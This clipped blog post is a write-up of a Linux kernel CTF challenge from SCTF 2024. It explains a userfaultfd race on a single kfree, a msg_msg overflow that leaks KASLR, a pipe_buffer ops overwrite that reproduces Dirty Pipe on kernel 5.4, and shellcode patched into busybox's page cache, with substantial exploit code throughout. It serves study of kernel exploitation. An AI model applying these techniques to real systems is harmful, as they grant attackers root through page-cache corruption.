---
title: kno_puts revenge - SCTF 2024
source: https://kiperz.dev/kernel/kno_puts-revenge/
source_host: kiperz.dev
clip_date: 2026-12-30T20:20:22+08:00
trace_id: c2dd5984-0e3e-47d4-b5c9-389d8ffa61aa
content_hash: 4717d7c6f44033d011336d24b724f7354f4875a311c324d7ba1b2d6fe5065cad
status: synced
tags:
  - 内核
  - 漏洞分析
series: null
feed_source: kiperZ·Android/内核
ai_summary: 单个 `kfree` 也能制造两次内存破坏：在 FREE 之前同时挂起两个 `write()`，它们各自仍持有缓冲区地址，于是能分别覆盖 `msg_msg`（用于泄漏 KASLR）和 `pipe_buffer`（旧内核上伪造 Dirty Pipe），最终在只读文件的页缓存中写入 shellcode 提权。
ai_summary_style: key-points
images_status:
  total: 6
  succeeded: 6
  failed_urls: []
notion_page_id: 44675244-d011-81cc-aa63-e7d37b2b9b03
ioc:
  cves:
    - CVE-2022-0847
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 单个 `kfree` 也能制造两次内存破坏：在 FREE 之前同时挂起两个 `write()`，它们各自仍持有缓冲区地址，于是能分别覆盖 `msg_msg`（用于泄漏 KASLR）和 `pipe_buffer`（旧内核上伪造 Dirty Pipe），最终在只读文件的页缓存中写入 shellcode 提权。
> 
> - **绕过认证：** 栈上的 `auth` 结构被多拷贝 1 字节，`password_20` 落在 `is_authenticated` 低位，设为 `1` 即可跳过随机密码校验。
> - **漏洞本质：** `write()` 先取 `g_chunk` 再调用 `copy_from_user`，且无锁；`userfaultfd` 可在缺页处阻塞拷贝，期间另一线程执行 FREE 并把其他对象占进该槽位。
> - **单次 FREE 的解法：** 必须在 FREE 前让两次写入同时在途（A 在 main，B 独占线程），用 `b_blocked`、`b_go` 两个标志控制顺序；第二次空闲由 `msgrcv` 消费消息时自动释放。
> - **精确覆盖：** 把用户缓冲区跨两页放置并让 `userfaultfd` 监视第二页，就可在指定偏移 `X` 只写入 8 字节：前面放 `X` 字节、总长写 `X+8`。
> - **泄漏与触发：** 把 `msg_msg.m_ts` 改为 `0x500`，越界读相邻 `tty_struct` 的 `ops`，再减去 `0x1073ce0` (=0x1073ce0) 得内核基址；之后 `pipe()` 复用该槽，`splice()` 指向 busybox 的页缓存，把 `ops` 改成 `anon_pipe_buf_ops` 后 `write()` 即落入文件。

## Introduction

kno_puts revenge is a Linux kernel challenge from SCTF 2024. The module gives you one kernel buffer. You can allocate it, write to it and free it. You cannot read it back, and you can only free it once. The goal is to read a root-owned flag from a uid 1000 shell.

The bug is a missing lock: `write()` can still be copying into the buffer while another thread frees it. `userfaultfd` holds that copy open for as long as needed. The race itself is a classic pattern. The difficulty is the single free, because the exploit needs two corruptions: one to leak the kernel base, one to use it.

The answer is to start both writes before the free and park them. Each one already holds the address of the buffer, so each one still lands there later, in whatever object has taken the place. The first hits a `msg_msg` and gives the leak. The second hits a `pipe_buffer` and gives a [Dirty Pipe](#dirty-pipe-on-54), on a kernel that is too old to have the original bug.

There is no ROP chain, and the exploit never controls RIP.

No source is provided. The claims below come from the disassembly of the module and of the kernel, and from repeated runs in a local VM. What I only reasoned is marked as such.

## The target

| Property | Value | Why it matters |
| --- | --- | --- |
| Kernel | `5.4.272`, x86_64, no symbols provided | Before 5.8, so pipes have no `CAN_MERGE` flag. |
| Module | `test.ko`, no source, `/dev/ksctf` mode 0666 | Any user can issue the ioctls. |
| CPUs | one (no `-smp`) | All threads share one slab freelist. No CPU pinning. |
| Memory cgroup caches | none, `kmalloc-cg-*` came in 5.14 | `msg_msg`, `tty_struct` and `pipe_buffer` share the plain `kmalloc-1024`. |
| KASLR | on  | A leak is needed. |
| SMEP, SMAP, KPTI | on  | No effect here, the exploit only touches data. |
| SELinux | its hooks run on message queues | One field of `msg_msg` must survive. |
| `userfaultfd` | `unprivileged_userfaultfd` is 1 | uid 1000 can block a kernel access on a page fault. |
| Flag | `/flag`, mode 0400, owned by root | The shell runs as uid 1000. |

One local trap: if you unpack the initramfs as a normal user and pack it again, every file belongs to uid 1000. The VM shell then owns `/flag` and `busybox`, and a “working” exploit proves nothing. Pack it with `cpio -o -H newc -R 0:0`.

## The module

The ioctl argument is 0x30 bytes. I reconstructed it from the binary:

```c
struct request
{
    char     password[0x20];        /* 0x00 */
    uint8_t  password_20;           /* 0x20, see below */
    uint8_t  pad[7];
    void    *user_out;              /* 0x28 */
};
```

| cmd | name | conditions | what it does |
| --- | --- | --- | --- |
| `0xfff0` | ALLOC | `user_out != NULL`, no buffer yet | `kmalloc(0x2e0)`, clear it, copy **its address** to `user_out` |
| `0xfff1` | FREE | `user_out == NULL`, buffer exists, free still allowed | set the pointer to NULL, `kfree`, forbid any later free |
| `write()` |     | `count <= 0x2e0`, buffer exists | `copy_from_user` into the buffer |

Some details decide the shape of the exploit:

-   ALLOC gives the heap address away. The module copies the pointer itself, not the content behind it.
-   0x2e0 bytes go to `kmalloc-1024`. Several useful kernel objects live there.
-   FREE works once per boot. A global flag starts at 1 and goes to 0 after the first `kfree`. Nothing sets it back. You can allocate a second buffer, but never free it.
-   FREE always returns 0, even when it did nothing.
-   `write()` returns the number of bytes *not* copied, so 0 means success.
-   There is no `read` and no `release`. If the exploit exits before the free, the buffer stays allocated and the next ALLOC fails until a reboot.

## Getting past the password

Before each command, the module draws 0x20 random bytes and compares them with our password. There is no way to guess them, and no need to. The structure on the kernel stack looks like this:

```c
struct auth
{
    char password[0x20];
    int  is_authenticated;
};
```

The code clears it, then copies **0x21** bytes of the request into it. The last byte falls on `is_authenticated`:

```c
if (strncmp(auth.password, random, 0x20) == 0)
    auth.is_authenticated = 1;

if (auth.is_authenticated != 1)
    return -EACCES;
```

![The request is copied into the auth structure with one byte too many: password\_20 lands on the low byte of is\_authenticated, which becomes 1](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bd7ad5be5d7e7036.svg)

When the comparison fails, the code does not reset the field. It only skips the line that sets it, so one byte is enough:

```c
request_t req = { .password_20 = 1, .user_out = user_out };
```

It must be exactly 1, since any other value fails the last test.

## The bug

`write()` reads the global pointer, then copies into it:

```c
if (count > 0x2e0 || g_chunk == NULL)
    return -1;

return copy_from_user(g_chunk, ubuf, count);
```

There is no lock. In the disassembly, the pointer is loaded into a local before the call to `_copy_from_user`. If FREE runs during the copy, it clears `g_chunk`, but the copy does not use `g_chunk` any more. It keeps its own copy of the address.

The copy reads a user buffer that we choose. If that buffer is on a page registered with `userfaultfd` that is not present yet, the kernel faults and sleeps. It resumes when a handler thread supplies the page with `UFFDIO_COPY`. In between, the handler can free the buffer and put another object in its place.

### Cutting one write in two

A simple version puts the whole buffer on the watched page. The delayed write then overwrites the new object from its first byte. That is a problem here, because the first fields are list pointers we would rather keep.

So the exploit maps two pages. Page 0 is present, page 1 is watched, and the buffer sits across the boundary:

```c
char *buff = map + page_size - 0x18;
write_chunk(buff, 0x20);
```

The kernel copies the first 0x18 bytes at once. At that moment the free has not happened, so they go into the module’s own buffer, where they do no harm. Then it faults on page 1. After the free and the reclaim, it copies the last 8 bytes, at `+0x18` of the new object.

![The buffer straddles two pages: the first 0x18 bytes reach the module’s buffer before the free, the last 8 bytes reach the msg\_msg that replaced it, and only change m\_ts](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6a0c89e72b41c5ac.svg)

This gives a precise tool. To overwrite 8 bytes at offset `X` of the new object, and nothing else:

-   place `X` bytes before the boundary;
-   write `X + 8` bytes in total.

## One free, two writes

The exploit needs two corruptions in this order:

1.  change an object so that it leaks the kernel base;
2.  change another object, with a value computed from that base.

In my [klibrary](https://kiperz.dev/kernel/klibrary/) exploit, each stage did its own free. One handler with a `stage` counter was enough: allocate, block, free, resume, then start again. That does not work here. After the free, `g_chunk` is NULL, so a new `write()` returns -1 before it reads our buffer. No read means no fault, and the handler waits forever.

The check on `g_chunk` happens once, at the start of `write()`. A call that has already passed it is not affected by the free. So both writes have to be **in flight at the same time**, before the free. I call them A and B:

|     | Thread that writes and blocks | Thread that resumes it | Purpose |
| --- | --- | --- | --- |
| **A** | `main` | `handler` | leak |
| **B** | `write_after_free` | `handler_bis` | attack |

A blocked `write()` blocks its whole thread. A can run in `main`, because its handler resumes it right away. B stays parked during the entire leak, so it needs a thread of its own.

Two flags keep the order right:

-   **`b_blocked`**: the handler of B sets it when the fault arrives. `main` waits for it before it starts the leak. Without it, the free could come first and B would be refused.
-   **`b_go`**: `main` sets it when the target object is in place. Without it, B would write too early.

![Timeline of the four threads: B is parked during the whole leak while the chunk goes from the module to a msg\_msg, then to a pipe\_buffer array; A writes into the first, B into the second](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/65f38fc0db53d0d0.svg)

In the diagram, follow the last column. The slot changes owner several times, while B keeps the same address from beginning to end.

One more piece is needed. FREE works once, but the slot has to be free **twice**: once for the leak object, once for the attack object. The second free comes from the kernel itself. Receiving a message frees its `msg_msg`.

### Checking B before using it

I tested this machinery alone first. After the leak, I sent a second message of 976 bytes into the slot and made B write 900 over its length. `msgrcv` returned 900. When the real attack fails later, this rules out the threads.

## Write A: leaking the kernel base

### The object

`msgsnd` allocates a header followed by the data of the message:

```c
struct msg_msg
{
    struct list_head m_list;        /* 0x00, next and prev */
    long             m_type;        /* 0x10 */
    size_t           m_ts;          /* 0x18, length of the data */
    void            *next;          /* 0x20, next segment */
    void            *security;      /* 0x28 */
    /* 0x30: data */
};
```

With 976 bytes of data, the total is `0x30 + 976 = 1024`: `kmalloc-1024`.

`msgrcv` uses `m_ts` to know how much to copy to userland. Write A replaces 976 with 0x500. The copy then runs past the end of the slot, into the next one.

![With the real length the read stops at the end of the slot; with m\_ts set to 0x500 it continues into the neighbouring tty\_struct and returns its ops pointer (not to scale)](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/72eb2143b209cc02.svg)

0x500 is a safe size. A message holds at most 0xfd0 bytes of data in its first allocation. Above that, the kernel would follow `next`, which is NULL here.

### The fields to leave alone

This is where the cut in the write pays off:

-   **`m_list`**: `msgrcv` unlinks the message, so it writes through both pointers. With junk in them, the kernel takes a general protection fault in `do_msgrcv`.
-   **`security`**: SELinux follows it on each receive. When a longer test write set it to 0, the kernel died on a NULL dereference in `selinux_msg_queue_msgrcv`.

Overwriting the header from its start is possible, since we know the heap address: both list pointers can point to the slot itself. Writing only `m_ts` avoids the question.

### No MSG_COPY

The usual way to read a corrupted message is `MSG_COPY`, which returns a message without removing it from the queue. It needs `CONFIG_CHECKPOINT_RESTORE`, and here the call fails with `ENOSYS`.

A normal `msgrcv` works too:

```c
ssize_t n = msgrcv(q, m, 0x500, 0, IPC_NOWAIT);
```

It uses the list pointers, which are intact. There is only one try, because it consumes the message. The buffer must also be at least as large as the forged `m_ts`, or the call fails with `E2BIG`.

This side effect is what the plan needs. Receiving the message **frees the slot again**.

### Something to read

The neighbour must hold a kernel pointer. `struct tty_struct` is a good fit: it is in the same cache, and its `ops` field, at `+0x18`, points to a table inside the kernel image.

The grooming happens before anything else:

```c
spray_tty_struct(fds, N_TTYS);              /* 32 x open("/dev/ptmx") */

for (int i = 0; i < N_TTYS; i++)
    if (i % 2 == 1)
        close(fds[i]);
```

Each `open("/dev/ptmx")` allocates two `tty_struct`, one per side of the terminal. Closing one descriptor out of two leaves holes between them. The module’s buffer goes into a hole, with a `tty_struct` after it.

The received data starts at `chunk + 0x30`, so the next slot starts at `0x400 - 0x30 = 0x3d0` in our buffer, and its `ops` is at `0x3d0 + 0x18 = 0x3e8`:

```c
kbase = *(u64 *) (out + 0x3e8) - 0x1073ce0;
```

To find `0x1073ce0`, compare the leaked value with the base in one boot. The low digits stay the same from one boot to the next, which confirms that it is always the same table. A cheap check is that the base must be a multiple of `0x200000`.

### Two mistakes in the grooming

**Opening the ttys after ALLOC.** I tested a version that sprays between ALLOC and the free. In three boots out of three, the message missed the slot, a `tty_struct` took it, and write A corrupted that one. The kernel then crashed in `tty_release`. With the ttys opened *before* ALLOC, it worked. The likely reason is that the spray fills the current slab and SLUB moves to another one. The freed slot then goes back to a slab that is no longer active, and the next allocation does not come from there.

**An uninitialised loop counter.** The loop above began as `for (int i; ...)`. It worked inside `main()`, by luck. Moved into a `groom()` function, it read another leftover value on the stack, the loop never ran, and no hole was made. The leak returned 0 on every boot, and the “base” was `0xfffffffffef8c320`, which is `0 - 0x1073ce0`.

## Dirty Pipe on 5.4

We now have the kernel base, a free slot at a known address, and one parked write of 8 bytes. The usual next step is code execution, with a fake `ops` table in a `tty_struct` or a `pipe_buffer`. There is a shorter way.

### Two ways to fill a pipe

When a file is read or executed, the kernel keeps its pages in memory. This is the page cache, and every process that uses the file shares the same pages.

A pipe is an array of 16 slots, each one pointing to a page:

```c
struct pipe_buffer
{
    struct page *page;              /* 0x00 */
    unsigned int offset, len;       /* 0x08, 0x0c */
    const struct pipe_buf_operations *ops;   /* 0x10 */
    unsigned int flags;             /* 0x18 */
    unsigned long private;          /* 0x20 */
};                                  /* 0x28 */
```

It can be filled in two ways:

|     | `write()` to the pipe | `splice()` from a file |
| --- | --- | --- |
| **Page** | a fresh one, private to the pipe | **the page-cache page of the file** |
| **Data** | copied in | not copied, the slot points at the page |
| **`ops`** | `&anon_pipe_buf_ops` | another table, for file pages |

“Anon” means anonymous: the page belongs to no file. If it has room left, the next `write()` continues in the same page. This is a merge.

Merging must be forbidden after a `splice()`. Otherwise the next `write()` to the pipe would modify the file, with no permission check.

### What decides

The original Dirty Pipe, CVE-2022-0847, is a bug around `PIPE_BUF_FLAG_CAN_MERGE`. That flag only appeared in 5.8. Older kernels decide in another way, and the disassembly of `pipe_write` shows it:

```fallback
ffffffff811e3b04:  cmpq   $0xffffffff8201a740,0x10(%r8)
ffffffff811e3b0c:  jne    ...
```

`%r8` is the last slot in use, and `0x10(%r8)` is its `ops` field. In C, the test amounts to this:

```c
if (buf->ops == &anon_pipe_buf_ops && offset + chars <= PAGE_SIZE)
    /* append to buf->page, at offset = buf->offset + buf->len */
```

-   **Anonymous page**: the kernel appends to it, which is harmless.
-   **File page**: the kernel does not merge. The `write()` still succeeds, but its data goes to a new page, and the file stays intact.

The pointer sets the type of the page. Whoever controls these 8 bytes decides whether the kernel may write to the page.

The module does not have CVE-2022-0847. We do not need it, since we can write the field ourselves.

This comparison is also the safest way to find the address. `anon_pipe_buf_ops` is data and does not appear in the symbols that `vmlinux-to-elf` recovers. Searching for the table by content is ambiguous: three identical ones sit next to each other, at `+0x101a700`, `+0x101a720` and `+0x101a740`. `pipe_write` names the right one:

```bash
vmlinux-to-elf bzImage vmlinux
objdump -d vmlinux --disassemble=pipe_write | grep 'cmpq.*0x10('
```

### The attack

```c
int p[2];
pipe(p);                                     /* takes the free slot */

loff_t off = X - 1;
splice(fd, &off, p[1], NULL, 1, 0);          /* slot 0 -> page of the file */

finish_b();                                  /* write B changes ops */

write(p[1], data, len);                      /* lands in the file */
```

The array takes `16 * 0x28 = 0x280` bytes, which is `kmalloc-1024` again. It gets the slot that `msgrcv` has just freed.

Write B targets `ops` at `+0x10`, so the rule from before gives 0x10 bytes before the boundary and 0x18 in total. The other fields stay as `splice()` left them:

| Field | After `splice()` | After write B |
| --- | --- | --- |
| `page` | busybox | busybox |
| `offset` | `0x24f` | `0x24f` |
| `len` | 1   | 1   |
| `ops` | file page | **`&anon_pipe_buf_ops`** |

The kernel now takes the page for a private one, but it is still the page of busybox. The next `write()` lands at `0x24f + 1 = 0x250` in that page, which is `0x2250` in the file: the entry point, computed [below](#where-to-write).

![Three steps on the same pipe slot: splice points it at the busybox page, write B changes only ops, then a write to the pipe is appended to the busybox page](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/84c58b666e9ead04.svg)

**Why `X - 1`.** A merge does not choose where it writes. It continues right after what the slot already holds, at `offset + len`. To write at position `X` of the file, we splice the single byte before it. That byte is not modified. It only places the cursor.

This leaves a few limits:

-   the first byte of a page cannot be written, as nothing comes before it in that page;
-   the write must not go past the end of the page;
-   the file cannot grow.

**Why permissions do not stop it.** They are checked when the file is opened, and we open it read-only, which is allowed. After that we write to a pipe, and the pipe is ours. The kernel never sees a write to busybox. The change exists only in memory, but every process that runs busybox uses that same page.

**Why this order.** `splice()` sets `ops` when it fills the slot. If B came first, `splice()` would overwrite its value with the normal one.

As a first test I wrote eight `A` at position 16 of `/init`, a file owned by root and opened read-only by uid 1000:

```fallback
  +0x000  0x732f6e69622f2123
  +0x008  0x20642d205b0a0a68
  +0x010  0x4141414141414141
  +0x018  0x207269646b6d207c
```

## From a file write to root

The file to modify must be readable by us, and executed by root *afterwards*. The end of `/init` provides one:

```bash
setsid /bin/cttyhack setuidgid 1000 /bin/sh

poweroff -d 0 -f
```

When our shell exits, `init` goes on and runs `poweroff` as root. That command is a link to `/bin/busybox`. If the entry point of busybox contains our code, root runs it.

`/etc/passwd` does not exist in this VM. `/init` itself is already running, and it is small enough that the shell has probably read all of it.

### Where to write

`readelf` gives an address in memory, and `splice()` needs a position in the file:

```fallback
Entry point address:               0x402250
LOAD  0x001000 0x0000000000401000 ... 0x1f904d 0x1f904d R E 0x1000
```

```fallback
X = entry - VirtAddr + Offset = 0x402250 - 0x401000 + 0x1000 = 0x2250
```

The splice offset is `0x224f`. The entry point is at `0x250` in its page, which leaves 0xdb0 bytes. The shellcode takes 88.

### The shellcode

It does not need to raise its privileges, since root starts it:

```asm
sub    rsp, 0x400
movabs rdi, 0x67616c662f        ; "/flag\0\0\0"
push   rdi
mov    rdi, rsp
xor    rsi, rsi
xor    rdx, rdx
mov    rax, 2                   ; open("/flag", O_RDONLY)
syscall
mov    rdi, rax
mov    rsi, rsp
mov    rdx, 0x400
xor    rax, rax                 ; read(fd, rsp, 0x400)
syscall
mov    rdx, rax
mov    rdi, 1
mov    rsi, rsp
mov    rax, 1                   ; write(1, rsp, n)
syscall
xor    rdi, rdi
mov    rax, 60                  ; exit(0)
syscall
```

It contains NUL bytes, which is fine: `write()` copies a fixed length. In C, use `sizeof`, not `strlen`.

After the exploit, the only thing to type is `exit`, which is built into the shell. Any other command would start busybox again, and run the shellcode as uid 1000.

### A root shell instead

Replacing the shellcode with `execve("/bin/sh")` does not work. `/bin/sh` is a link to busybox, so it runs the shellcode again, which calls `execve` again, forever. In a test, the VM just hung after `exit`.

The fix is to copy busybox to `/tmp/busybox` **before** patching it, and to run that copy with `argv[0] = "sh"`:

```c
execve("/tmp/busybox", (char *[]) { "sh", NULL }, NULL);
```

This gives a root shell after `exit`. The commands in `/bin` are still patched there, and each one opens another shell. The intact copy has to be called by name:

```fallback
/ # /tmp/busybox id; /tmp/busybox cat /flag
uid=0 gid=0
SCTF{tset}
```

![The full chain: two writes parked before the only free, a leak through msg\_msg, a pipe\_buffer whose ops is swapped, shellcode in busybox, then init runs poweroff as root](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7fc39bf9c9b4b53e.svg)

## The exploit

Error handling is left out. The handler of A frees the buffer, reclaims it and resumes the write in one go:

```c
static void *handler(void *arg)
{
    int uffd = *(int *) arg;
    struct uffd_msg msg;

    read(uffd, &msg, sizeof msg);            /* write A is now blocked */

    free_chunk();                            /* the only free */

    char data[976];
    memset(data, 0x41, sizeof data);
    q = spray_msg_msg(1024, 1, data);        /* one message, same slot */

    char *src = map_page();
    u64 size = 0x500;
    memcpy(src, &size, 8);                   /* becomes m_ts */
    resolve_fault(uffd, &msg, src);          /* UFFDIO_COPY */

    return NULL;
}
```

The handler of B has no free and no spray. It waits:

```c
static void *handler_bis(void *arg)
{
    int uffd = *(int *) arg;
    struct uffd_msg msg;

    read(uffd, &msg, sizeof msg);            /* write B is now blocked */
    b_blocked = 1;

    while (b_go == 0)
        sched_yield();

    char *src = map_page();
    u64 ops = kbase + ANON_PIPE_BUF_OPS;     /* kbase is known by now */
    memcpy(src, &ops, 8);
    resolve_fault(uffd, &msg, src);

    return NULL;
}
```

`map_page()` and `resolve_fault()` stand for the `mmap` and `UFFDIO_COPY` calls, to keep the listing short. The value of `ops` has to be computed *after* the loop. Before it, the leak has not happened and `kbase` is 0.

B is started by one function and completed by another, with the whole leak in between:

```c
static void *write_after_free(void *arg)
{
    write_chunk(map_b + page_size - 0x10, 0x18);
    return NULL;
}

void setup_write(void)
{
    uffd_b = setup_uffd(&map_b);
    pthread_create(&handler_th, NULL, handler_bis, &uffd_b);
    pthread_create(&writer_th, NULL, write_after_free, NULL);

    while (!b_blocked)
        sched_yield();
}

void finish_b(void)
{
    b_go = 1;
    pthread_join(writer_th, NULL);
    pthread_join(handler_th, NULL);
}
```

The descriptor, the mapping and the threads of B are global. `setup_write()` returns while its threads are still running, so nothing they use can live on its stack.

`main()` gives the order of the chain:

```c
int fd = open("/bin/busybox", O_RDONLY);

groom();                                     /* ttys, then holes     */
leak_slub();                                 /* ALLOC                */
setup_write();                               /* park B               */
leak_kaslr();                                /* park A, free, leak   */

int p[2];
pipe(p);                                     /* reclaim the slot     */
loff_t off = BUSYBOX_ENTRY - 1;
splice(fd, &off, p[1], NULL, 1, 0);

finish_b();                                  /* ops -> anon          */
write(p[1], sc, sizeof(sc));                 /* patch busybox        */

char check[sizeof sc];
pread(fd, check, sizeof check, BUSYBOX_ENTRY);
puts(memcmp(check, sc, sizeof sc) ? "[!] not patched" : "[+] busybox patched");
```

busybox is opened first, to keep the time between the second free and `pipe()` as quiet as possible.

## Run evidence

A local run with the original initramfs, started by the init script as uid 1000. The local flag is a placeholder:

```fallback
uid=1000 gid=1000 groups=1000
cat: can't open '/flag': Permission denied
[*] SLUB = 0xffff9e2d8e056000
[*] Kernel Base = 0xffffffff86a00000
[+] busybox patched
SCTF{tset}
[    0.669279] Kernel panic - not syncing: Attempted to kill init! exitcode=0x00000000
```

The panic is expected. The shellcode replaced `poweroff`, so `init` reaches the end of its script and exits, which the kernel does not accept. The flag is printed before.

## Limits

-   One attempt per boot. After the free, the module cannot free anything again.
-   The offsets of the tty table and of `anon_pipe_buf_ops` are only valid for this build, and the entry point only for this busybox.
-   The end of the chain depends on `init` running a busybox command as root after the shell. On another target, another file would be needed.
-   The change to busybox is only in memory. Here the root filesystem is in memory too, so it lasts until the reboot.
-   `userfaultfd` must catch faults that come from the kernel. Later kernels restrict this by default for unprivileged users.
-   From 5.8 on, `flags` decides, not `ops`. The same idea applies, with a different field.

## Wrap-up

-   A single free can lead to several corruptions. Every call that still holds the pointer makes its own write, and how many of those calls exist is up to us.
-   A free can come from somewhere else. The module allowed one, and `msgrcv` provided the second.
-   Splitting a buffer across two pages does more than block a copy. It also chooses which bytes reach the old object and which ones reach the new one.
-   Test each part with a harmless target. A message length of 900 and eight `A` in `/init` made the last step easy to trust.
-   A technique is not tied to its CVE. Dirty Pipe misleads the kernel about who owns a page, through a flag in 5.8 and through a pointer in 5.4.
